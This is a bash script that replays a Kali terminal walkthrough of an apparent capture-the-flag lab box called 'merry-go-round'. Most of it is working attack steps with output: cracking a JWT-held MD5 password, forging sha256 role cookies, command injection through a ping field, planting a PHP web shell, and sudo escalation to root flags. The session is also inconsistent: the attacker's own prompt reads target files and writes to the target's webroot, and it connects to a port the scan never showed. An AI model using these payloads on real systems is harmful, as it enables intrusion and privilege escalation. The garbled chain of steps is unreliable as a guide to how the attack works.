#!/usr/bin/env bash
# kali_merry_go_round.sh
# Kali Linux terminal replay - Merry-Go-Round engagement (10.150.150.100)
# Press ENTER to step through the session.

clear

cat <<'__CHUNK__'
[1;36mKali GNU/Linux Rolling 2026.1  x86_64[0m
[90m[0m
[1;33m target : 10.150.150.100   box: merry-go-round[0m
[1;33m flags  : FLAG73  FLAG74  FLAG75  FLAG76[0m

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mnmap -sT -Pn -sV -p22,80,5000 10.150.150.100[0m
Starting Nmap 7.80 ( https://nmap.org ) at 2026-12-15 03:47 +08
Nmap scan report for 10.150.150.100
Host is up (0.18s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
5000/tcp open  http    Werkzeug httpd 1.0.1 (Python 3.6.9)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s http://10.150.150.100:5000/[0m
<!DOCTYPE html>
<html>
<head>
	<title>Index</title>
</head>
<body>
	<form action="/authenticate" method="post">
		<!-- I like your curiosity... try harder! -->
		<div class="container">
			<label for="uname"><b>Username</b></label>
			<input type="text" placeholder="Enter Username" name="uname" ...>
			<label for="psw"><b>Password</b></label>
			<input type="password" placeholder="Enter Password" name="psw" ...>
[...]
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s -d '' http://10.150.150.100:5000/authenticate[0m
HTTP/1.0 500 INTERNAL SERVER ERROR
Server: Werkzeug/1.0.1 Python/3.6.9

KeyError: 'uname'  // Werkzeug Debugger

  File "/home/twinkle/door/app.py", line 28, in authenticate
    user = request.form['uname']
    password = request.form['psw']
    if user == user_name and password == user_pass:
        resp = make_response(redirect(url_for("landing")))
        resp.set_cookie(cookie_role, cookie_role_user)
        return resp
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mnc 10.150.150.100 8834[0m
>> eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiaXRzbWUiLCJwYXNzIjoiZWJkNTU2ZTZkZmM5OWRiZWQyOTY3NWNlMWM2YzY4ZTUifQ.brQ7vY1iKvbqnR7N7i3hm-IFYUDImnJKijGXhVz44cg

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mpython3 -c "import base64,json; t='eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiaXRzbWUiLCJ...'; print(json.loads(base64.urlsafe_b64decode(t.split('.')[1]+'==')))"[0m
{'user': 'itsme', 'pass': 'ebd556e6dfc99dbed29675ce1c6c68e5'}
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mecho -n sun | md5sum[0m
ebd556e6dfc99dbed29675ce1c6c68e5  -
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mecho -n 'john:user' | sha256sum[0m
31aa122aadadc1507db5da71cc85fb1f943c931ce265e52e0544d52c7665c6ff  -
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s -H 'Cookie: role=31aa122aadadc1507db5da71cc85fb1f943c931ce265e52e0544d52c7665c6ff' http://10.150.150.100:5000/landing[0m
<h1> Welcome john </h1>
[1;31mFLAG73=26ABDA36DFAE4CBA32ADB2DD5B53EFCFC60875C4[0m

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mecho -n 'john:admin' | sha256sum[0m
b7ea426b84a5a44ddeabcd2cdc0f6e42a4fd65be4756beeb5ebeb5cc73c23c06  -
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s -H 'Cookie: role=b7ea426b84a5a44ddeabcd2cdc0f6e42a4fd65be4756beeb5ebeb5cc73c23c06' http://10.150.150.100:5000/landing[0m
<h1> Welcome Admin! </h1>
<!-- Open sesame! -->
<form action="/landing" method="post"> <input name="target"> ...</form>
[1;31mFLAG74=BCE09F9895DED436359E935D0F77B1CDAE3CBC02[0m

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s -H 'Cookie: role=b7ea...c06' --data-urlencode 'target=127.0.0.1; id; hostname' http://10.150.150.100:5000/landing[0m
<h3> Connectivity Result: </h3>
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.019 ms
--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss
uid=1001(twinkle) gid=1002(mundane) groups=1002(mundane)
merry-go-round
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcat /home/twinkle/flag76.txt[0m
[1;31mFLAG76=342E17655889D42D4B90E3985BFFB53E6D2EE36F[0m

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mprintf '%s' '<?php system($_GET["c"]); ?>' > /var/www/html/x.php[0m
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32mcurl -s 'http://10.150.150.100/x.php?c=id'[0m
uid=1000(happy) gid=1000(happy) groups=1000(happy),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32msudo -n -l[0m
User happy may run the following commands on merry-go-round:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;34m┌──(hazira@kali)-[~][0m
[1;34m└─$ [0m[1;32msudo -n cat /home/happy/flag75.txt[0m
[1;31mFLAG75=384FA60682220A6AAA314E6A03059215D34A2225[0m

__CHUNK__
read -r _

cat <<'__CHUNK__'
[1;33m── 4/4 flags captured ──[0m
__CHUNK__

echo
read -r -p "session ended - press ENTER to close" _
